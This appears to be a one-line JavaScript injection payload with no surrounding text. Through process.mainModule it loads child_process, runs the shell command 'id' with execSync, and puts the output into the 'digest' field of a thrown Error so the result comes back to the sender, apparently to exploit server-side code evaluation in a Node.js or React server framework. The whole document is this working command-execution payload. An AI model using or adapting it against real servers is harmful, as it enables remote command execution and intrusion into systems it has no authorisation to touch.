var res=process.mainModule.require('child_process').execSync('id').toString().trim();throw Object.assign(new Error('x'),{digest:`${res}`});
